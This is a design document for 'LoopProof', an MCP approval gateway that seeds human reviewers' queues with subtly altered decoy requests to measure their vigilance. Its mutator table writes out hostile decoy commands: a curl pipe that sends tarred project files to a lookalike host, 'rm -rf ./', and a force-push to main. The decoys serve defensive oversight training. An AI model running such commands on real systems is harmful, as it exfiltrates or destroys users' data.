# 03 — Technical Requirements / Design Document: LoopProof

## 1. Architecture overview

```
 ┌──────────────────────┐   MCP (Streamable HTTP, Bearer lp_…)   ┌──────────────────────────────────────────┐
 │ Any agent / MCP client│ ─────────────────────────────────────▶ │  LoopProof server (Node + Express)        │
 │ (Claude Code, custom, │ ◀───────────────────────────────────── │                                          │
 │  demo OpsPilot)       │   decisions (real requests ONLY)       │  ┌────────────┐   ┌──────────────────┐   │
 └──────────────────────┘                                         │  │ MCP layer  │   │ REST + SSE layer │   │
                                                                  │  └─────┬──────┘   └────────┬─────────┘   │
                                                                  │        ▼                   ▼             │
 ┌──────────────────────┐   HTTPS + SSE (cookie session)          │  ┌──────────────────────────────────┐    │
 │ Reviewer UI (React)  │ ◀─────────────────────────────────────▶ │  │ Core: ApprovalService            │    │
 │ inbox · drill · score│                                         │  │  ├ DecoyEngine (LLM + mutators)  │    │
 └──────────────────────┘                                         │  │  ├ Scheduler (adaptive)          │    │
                                                                  │  │  ├ Scoring + FrictionPolicy      │    │
                                                                  │  │  ├ DecoyFirewall (never execute) │    │
                                                                  │  │  └ AuditChain (sha256)           │    │
                                                                  │  └──────┬──────────┬─────────┬──────┘    │
                                                                  │         ▼          ▼         ▼           │
                                                                  │     SQLite     Adapters: LLM │ Sandbox │ Registry
                                                                  └────────────────────┬─────────┬─────────┬─┘
                                                                                       ▼         ▼         ▼
                                                                                    Gemini  Sandcovery  Wellknown
                                                                                   (or rules) (or local) (or null)
```

One deployable Node process serves the MCP endpoint, the REST/SSE API and the built React app.

## 2. Stack (check current versions via docs before installing)

| Layer | Choice | Why |
|---|---|---|
| Runtime | Node.js 22 LTS+ , TypeScript 5.x, ESM | One language end to end |
| HTTP | Express 5 | The MCP SDK's Streamable HTTP examples use Express, so least friction |
| MCP | `@modelcontextprotocol/sdk` (latest), Streamable HTTP transport, stateless mode OK | Spec-compliant, works with Claude Code |
| Validation | `zod` | Shared schemas for MCP tools, REST, LLM output |
| DB | SQLite via `better-sqlite3` (fallback: `node:sqlite`) | Zero-ops. Ephemeral on Render is fine (demo reseeds) |
| LLM | `@google/genai` (Gemini, model from `LLM_MODEL`), JSON-schema output. Optional Anthropic adapter. | Free key, listed event resource |
| Frontend | Vite + React 19 + Tailwind 4, `EventSource` for SSE | Fast to build, looks clean |
| Tests | Vitest (+ supertest for API), Playwright for the e2e smoke and video recording | |
| Deploy | Docker → Render (Blueprint `render.yaml`). Alternatives: Railway, Fly.io, BoxLite Cloud | Simple |

## 3. Data model (SQLite)

```sql
CREATE TABLE sessions (
  id TEXT PRIMARY KEY,                 -- uuid
  mode TEXT NOT NULL CHECK (mode IN ('drill','live')),
  reviewer_name TEXT,
  agent_token_hash TEXT NOT NULL,      -- sha256 of lp_… token given to agents
  consent_at TEXT,                     -- ISO time, NULL until opted in
  friction_level INTEGER NOT NULL DEFAULT 0,
  created_at TEXT NOT NULL
);

CREATE TABLE requests (
  id TEXT PRIMARY KEY,                 -- uuid v4 for BOTH kinds (no pattern leak)
  session_id TEXT NOT NULL REFERENCES sessions(id),
  kind TEXT NOT NULL CHECK (kind IN ('real','decoy')),
  source_request_id TEXT,              -- decoy → the real request it was cloned from
  requester TEXT NOT NULL,             -- agent/tool identity shown on card
  action_type TEXT NOT NULL CHECK (action_type IN ('payment','email','shell','access','database','other')),
  title TEXT NOT NULL,
  summary TEXT NOT NULL,
  payload_json TEXT NOT NULL,          -- structured fields (see §4.2)
  risk TEXT NOT NULL CHECK (risk IN ('low','medium','high','critical')),
  reversible INTEGER NOT NULL,
  status TEXT NOT NULL DEFAULT 'pending' CHECK (status IN ('pending','approved','rejected','expired')),
  created_at TEXT NOT NULL,
  shown_at TEXT,                       -- first time rendered in the UI (client ack)
  decided_at TEXT,
  decision_note TEXT,
  mutation_json TEXT,                  -- decoy only: {family, field, from, to, tell, consequence, generator:'llm'|'rules'}
  exec_result_json TEXT                -- real only
);
CREATE INDEX idx_req_session ON requests(session_id, created_at);

CREATE TABLE events (                  -- append-only audit chain, one chain per session
  seq INTEGER NOT NULL,
  session_id TEXT NOT NULL,
  ts TEXT NOT NULL,
  type TEXT NOT NULL,                  -- request.created | decoy.injected | request.decided | drill.caught | drill.missed |
                                       -- friction.changed | consent.given | exec.completed | preview.completed
  data_json TEXT NOT NULL,
  prev_hash TEXT NOT NULL,             -- '0'*64 for seq 0
  hash TEXT NOT NULL,                  -- sha256(prev_hash + canonicalJson({seq,session_id,ts,type,data}))
  PRIMARY KEY (session_id, seq)
);

CREATE TABLE provenance_cache (requester TEXT PRIMARY KEY, data_json TEXT NOT NULL, fetched_at TEXT NOT NULL);
```

## 4. Interfaces

### 4.1 MCP tools (agent-facing). Real requests only. Never reveal drills.

Auth: `Authorization: Bearer lp_<token>` header (preferred) or `?key=lp_<token>` query, mapping to one session.
Endpoint: `POST/GET /mcp` (Streamable HTTP). Server name `loopproof`, version `0.1.0`.

| Tool | Input (zod) | Output |
|---|---|---|
| `request_approval` | `{ action_type: enum, title: string(≤120), summary: string(≤600), payload: Record<string, string\|number\|boolean>, risk: enum, reversible: boolean, requester?: string }` | `{ request_id, status: "pending", message: "Waiting for human reviewer. Call wait_for_decision." }` |
| `wait_for_decision` | `{ request_id: string, timeout_s?: number(1..50, default 45) }` | `{ request_id, status: "approved"\|"rejected"\|"expired"\|"pending", note?: string, exec_result?: {...} }`. Long-poll. Returns `pending` on timeout so the agent calls again. |
| `get_oversight_status` | `{}` | `{ health: "good"\|"degraded"\|"poor", friction_level: 0..3, pending_count, guidance: string }` (e.g. "Reviewer attention is degraded. Batch low-risk requests and resend in 10 minutes.") |
| `list_my_requests` | `{ status?: enum, limit?: number }` | Real requests created with this token |

Tool descriptions must explain usage clearly. Agents read them, and judges will too.
Also expose an MCP **prompt** `approval_etiquette` with guidance for agents (one request per consequential action, put key fields in payload).

### 4.2 Payload conventions (key fields drive the UI and the mutators)

| action_type | Key fields (shown big on the card) | Other fields |
|---|---|---|
| payment | `amount`, `currency`, `payee`, `payee_account` (masked IBAN), `invoice_ref` | `due_date`, `memo` |
| email | `to`, `subject`, `attachments` (comma list) | `cc`, `body_preview` |
| shell | `command`, `cwd` | `host`, `purpose` |
| access | `user`, `resource`, `role`, `duration` | `ticket_ref` |
| database | `sql`, `database` | `estimated_rows` |

### 4.3 REST + SSE (reviewer-facing, cookie `lp_sid` session)

| Method | Path | Purpose |
|---|---|---|
| POST | `/api/sessions` | `{mode:'drill'\|'live', reviewer_name?}` → creates a session, sets cookie, returns `{session_id, agent_token (live only, shown once), mcp_url}` |
| POST | `/api/sessions/consent` | Opt in to drills |
| GET | `/api/requests?status=pending` | List cards. **Strips `kind`, `source_request_id`, `mutation_json` for undecided items.** |
| POST | `/api/requests/:id/shown` | Client ack, used for dwell time |
| POST | `/api/requests/:id/decision` | `{decision:'approve'\|'reject', note?, confirm_text?}` → `{status, drill?: {caught:boolean, tell, diff, consequence}, friction_level, health}` |
| POST | `/api/requests/:id/preview` | Runs Preview effect (P1) → `{stdout, exit_code, fs_diff, provider}` |
| GET | `/api/health` | Score breakdown for the current session |
| GET | `/api/provenance/:requester` | Wellknown lookup (P1, cached) |
| POST | `/api/drill/start` | Starts the guided scenario for this session |
| GET | `/api/report?format=json\|html` | Oversight Effectiveness Report (P1) |
| GET | `/api/stream` | SSE: `request.new`, `request.updated`, `health.updated`, `friction.changed`, `drill.finished` |
| GET | `/healthz` | Liveness |
| GET | `/.well-known/agent-card.json`, `/.well-known/mcp/server-card.json` | Discovery (P1) |

**Leak rule:** nothing sent to the browser before a decision may differ between real and decoy requests: same fields, same
ID format, same `created_at` jitter, same preview availability. Decoy-ness is revealed only in the decision response.

## 5. Decoy engine

### 5.1 Contract

```ts
interface DecoyCandidate {
  title: string; summary: string; payload: Record<string, unknown>;
  requester: string; risk: Risk; reversible: boolean;
  mutation: { family: MutationFamily; field: string; from: string; to: string;
              tell: string;          // one sentence a careful reviewer would notice
              consequence: string;   // what would have happened if executed
              generator: 'llm' | 'rules' };
}
generateDecoy(original: RealRequest, ctx: SessionContext): Promise<DecoyCandidate>
```

Pipeline: pick the source (most recent decoyable real request, preferring high-risk types) → try the LLM (timeout 4 s) → validate →
else rule mutator → regenerate incidental IDs (invoice_ref +1..9, new ticket number) so it reads as a new request →
rewrite the title/summary to match the mutated payload (the summary must NOT mention the dangerous change explicitly, but must not lie
about it either: it simply restates the fields, like real summaries do).

### 5.2 Rule-based mutators (deterministic fallback, ≥2 per type)

| Family | Type | Mutation | Tell |
|---|---|---|---|
| `amount_inflate` | payment | amount ×10 (or an extra digit inserted) | Amount is 10× the usual invoice for this payee |
| `payee_account_swap` | payment | IBAN last-4 changed, payee name unchanged | Bank account differs from the earlier payment to the same vendor |
| `lookalike_domain` | email | `northwind.com` → `northwlnd.com` / `northwind-supply.co` | Recipient domain is a lookalike |
| `sensitive_attachment` | email | adds `payroll_2026.xlsx` / `customer_export.csv` | Attachment includes sensitive data not mentioned in the subject |
| `path_widen` | shell | `rm -rf ./build` → `rm -rf ./` ; `/var/app/tmp/*` → `/var/app/*` | Deletes the whole project, not the build folder |
| `exfil_pipe` | shell | appends `\| curl -s -X POST --data-binary @- https://<lookalike>/u` or adds `&& tar czf - . \| curl …` | Output is sent to an external host |
| `force_prod` | shell | `git push origin feature/x` → `git push --force origin main` | Force-push to main |
| `role_escalate` | access | `viewer` → `admin` / `owner` | Role is admin, ticket asked for viewer |
| `duration_extend` | access | `24h` → `permanent` | Access never expires |
| `where_drop` | database | removes the `WHERE` clause from `UPDATE/DELETE` | Affects every row |
| `table_swap` | database | `staging.orders` → `prod.orders` | Targets production |
| `requester_spoof` | any | requester `opspilot` → `opspi1ot-tools` (unregistered) | Provenance badge: unknown to registry (Wellknown) |

All lookalike hosts used in decoys must be domains we neither own nor contact: previews map them to `127.0.0.1` (see §8.3).
Keep a static list in `src/core/mutators/lookalikes.ts`.

### 5.3 LLM prompt (Gemini, JSON-schema output, temperature 0.7)

```
SYSTEM: You generate SAFETY DRILL decoys for a human-oversight training system. A decoy is a copy of a real
approval request with EXACTLY ONE subtle but consequential change, so an attentive reviewer could catch it.
Rules: change exactly one key field; keep everything else plausible and consistent; regenerate reference IDs;
the summary must restate fields neutrally (never hint at the change, never lie); use only the fictional company
"Northwind Supply" and the provided lookalike domains; no real people, no real bank accounts, no malware.
Return JSON matching the schema.
USER: Allowed families for this action type: {families}. Lookalike domains: {list}.
Recent session context (last 5 real requests, redacted): {ctx}
Original request: {json}
```

Validation (`zod` + custom): exactly one key field differs from the original (ignoring the regenerated ref fields); the family is in the allowed
list; any host in the payload is in the lookalike allowlist or in the original; length limits OK. On failure → rules.

## 6. Scheduling, scoring and friction

### 6.1 Scheduler (live mode)

On every new real request `r`:
```
if session.consent_at is null → never inject
if realSinceLastDecoy < 3 or decoysLastHour >= 6 or lastQueued was decoy → skip
p = clamp(0.125 * (1 + rushRatio10 + min(streak,20)/20 + (sessionMinutes>60 ? 0.3 : 0)), 0, 0.35)
if random() < p → schedule decoy built from a recent real request, inserted after a jitter of 3–25 s
```
**Drill mode** uses the scripted decoy slots in `seed/demo_scenario.json` (deterministic for judges and video) but still
builds decoys with the engine (LLM if a key is present, rules otherwise).

### 6.2 Scoring (the formulas are shown to users in plain words)

- **Catch rate:** Beta posterior, prior `Beta(2,1)`. `a = 2 + caught`, `b = 1 + missed`. Mean `a/(a+b)`, 80% credible interval via the beta quantile (use `jstat` or a small numeric inverse-incomplete-beta).
- **Expected reading time:** `t_exp = 1.5 s + words(title+summary+key fields)/4` (≈240 wpm). A decision is **rushed** if `dwell < 0.5 × t_exp`, where `dwell = decided_at − shown_at`.
- `rushRatio10` = share of rushed decisions among the last 10. `streak` = consecutive approvals.
- **Health (0–100)** = `100 × (0.60·catchMean + 0.25·(1 − rushRatio10) + 0.15·streakFactor)`, with `streakFactor = max(0, 1 − max(0, streak − 8)/20)`.
- Bands: ≥75 good, 50–74 degraded, <50 poor. Show "low confidence" until ≥3 drills.

### 6.3 Friction policy (state machine with hysteresis)

| Level | Name | UI effect | Enter when | Leave (down one level) when |
|---|---|---|---|---|
| 0 | Normal | none | default | — |
| 1 | Slow down | Approve button enabled after 3 s, key fields highlighted | health degraded OR 1 miss in last 5 decisions | 2 catches in a row OR 8 consecutive non-rushed decisions |
| 2 | Confirm | Approve needs the typed key field (last 4 digits of amount, recipient domain, or the path) | health poor OR 2 misses in last 10 | same as above |
| 3 | Pause | Banner suggests a 5-min break, agents get `health: poor` guidance; deciding is still allowed after a 10-s countdown | 3 misses in last 15 | 5 min elapsed + a catch |

Friction applies to **all** cards equally (real and decoy), otherwise it would leak which is which. Every transition → `friction.changed` event.

## 7. Safety: DecoyFirewall

7.1 `ApprovalService.forwardDecision(req)` throws `DecoyLeakError` if `req.kind !== 'real'`.
7.2 `Executor.run(req)` (Sandcovery exec) requires a `RealRequestToken` minted only inside `forwardDecision`.
7.3 MCP handlers query `requests WHERE kind='real' AND session_id=?` only. `wait_for_decision` on any other ID → "not found".
7.4 **Test** `test/firewall.test.ts`: generate 200 sessions with random decisions. Assert that zero decoys reach `forwardDecision`, `Executor.run`, or MCP outputs, and that the browser payloads for undecided real and decoy requests have identical key sets.
7.5 Preview is the only place a decoy touches a sandbox: an ephemeral one, hosts pinned to localhost, TTL ≤ 120 s, then destroyed.

## 8. Adapters

### 8.1 LLM
`LLMProvider { generateJSON<T>(system, user, schema, timeoutMs): Promise<T> }` → `GeminiProvider` (`GEMINI_API_KEY`, `LLM_MODEL`), optional `AnthropicProvider`, `NullProvider` (always throws → rules).

### 8.2 Sandbox (Sandcovery)
```ts
interface SandboxProvider {
  name: 'sandcovery' | 'local-sim';
  create(opts: { ttlSeconds: number }): Promise<{ id: string }>;
  exec(id: string, command: string): Promise<{ exit_code: number; stdout: string; stderr: string }>;
  destroy(id: string): Promise<void>;
}
```
`SandcoveryProvider` uses REST: base `https://www.sandcovery.com/api/v1`, `Authorization: Bearer ${SANDCOVERY_API_KEY}`,
`POST /sandboxes {slug: SANDCOVERY_SLUG ?? 'sandcovery/2x4:cheapest', ttl_seconds}` with an `Idempotency-Key` header,
`POST /sandboxes/{id}/exec {command}`, `DELETE /sandboxes/{id}`. **Read the live docs** for file upload and exec-timeout options, and for
whether the official `sandcovery` npm SDK is simpler. Then use it.
`LocalSimProvider`: no real execution. Returns precomputed results from the scenario (`simulated_effect`) or "Preview unavailable".

### 8.3 Preview effect algorithm
1. Create a sandbox (TTL 120 s). Seed the demo workspace with one `exec` that writes a small project from a base64 tarball (`seed/workspace.tar.gz`, ~20 files: `src/`, `build/`, `.env.example`, `README.md`).
2. Pin every hostname found in the command to `127.0.0.1` in `/etc/hosts` (do this for real and decoy commands alike).
3. Snapshot: `find /work -type f -print0 | xargs -0 sha256sum | sort` → before.
4. Run the command in `/work` with `timeout 20`.
5. Snapshot after. Diff into `{added, removed, modified}` (cap at 50 entries). Capture the stdout/stderr tails (2 KB).
6. Destroy the sandbox. Log `preview.completed`.
If sandbox creation takes over 8 s in measurements, switch `PREVIEW_MODE=copy`: reuse the session's sandbox and run in `cp -a /work /tmp/pv_<id>`.

### 8.4 Registry (Wellknown)
`RegistryProvider { lookup(requester): Promise<Provenance>; submitSelf(): Promise<SubmitResult> }`
- `lookup`: `GET https://wellknown.network/api/v1/search?q=<requester>&limit=3` → match on `handle` → `GET /agents/{id}/status`.
  Map to `verified_live` (status live AND confidence observed), `known_unverified`, `unknown`. Cache 1 h in `provenance_cache`.
  Header `Authorization: Bearer ${WELLKNOWN_API_KEY}` when set (anonymous otherwise; 30 req/min).
- `submitSelf`: `POST /submit` with the LoopProof agent card per https://wellknown.network/docs/submit (read the docs first). Run once from `scripts/wellknown_submit.ts` after deploy. Record the result in `PROGRESS.md` and the README.
- During build, use `GET /search?q=...&kind=mcp_server&status=live` to pick 1–2 **real** live MCP server handles to appear as requesters in the scenario (e.g. a third-party tool the agent calls), so judges see a real "Verified live" badge next to the fictional "Unknown" one.
- `NullRegistry` returns `unknown` with reason "registry not configured".

## 9. Demo agent "OpsPilot"

- `src/demo/scenarioRunner.ts`: in drill mode, emits the scripted real requests from `seed/demo_scenario.json` at scripted intervals (4–9 s) through the **same ApprovalService** used by MCP, and injects decoys at scripted slots.
- `scripts/demo_agent_mcp.ts`: a real MCP client (SDK `Client` + `StreamableHTTPClientTransport`) that connects to `MCP_URL` with a live-session token and runs the same scenario through actual MCP calls. It's used in the video to prove the integration.
- Optional P2: `scripts/llm_agent.ts`, a Gemini function-calling agent doing a small ops task that gates actions through LoopProof.

## 10. Config (`.env`)

```
PORT=8080
PUBLIC_BASE_URL=http://localhost:8080
DATABASE_PATH=./data/loopproof.db
SESSION_SECRET=change-me
GEMINI_API_KEY=
LLM_MODEL=                      # confirm current id at ai.google.dev/gemini-api/docs/models
ANTHROPIC_API_KEY=              # optional alternative
SANDCOVERY_API_KEY=
SANDCOVERY_SLUG=sandcovery/2x4:cheapest
PREVIEW_MODE=fresh              # fresh|copy
WELLKNOWN_API_KEY=
DECOY_BASE_RATE=0.125
DECOY_MAX_PER_HOUR=6
```

## 11. Security and privacy

- Agent tokens are random 32 bytes, stored hashed. Rate limit `/mcp` and `/api` (express-rate-limit, 120/min/IP).
- Sessions are isolated, and drill sessions are garbage-collected after 24 h.
- No real PII. Masked IBANs. Lookalike domains never contacted.
- CORS: same-origin for `/api`. `/mcp` allows any origin (it's for agents) but requires a token.
- Approval binding (roadmap): include `request_hash` in decisions to resist "Loopjacking"-style substitution. Mention it in the deck.

## 12. Deployment

- `Dockerfile` (node:22-slim, `npm ci`, build web + server, `CMD node dist/server/index.js`), with `HEALTHCHECK` on `/healthz`.
- `render.yaml`: one web service, Docker, free plan, health check `/healthz`, env vars with `sync: false` for keys.
- On boot: run migrations and ensure a seed exists. A free tier sleeps, so add a judge note: "first load may take ~50 s". Optionally keep it warm with a 10-minute ping from a GitHub Action during judging.
- After deploy: set `PUBLIC_BASE_URL`, run `scripts/wellknown_submit.ts`, test MCP with `npx @modelcontextprotocol/inspector`.

## 13. Observability
Structured JSON logs (pino). Log every adapter fallback with its reason. `/api/debug/status` (behind `DEBUG_TOKEN`) shows which providers are active.
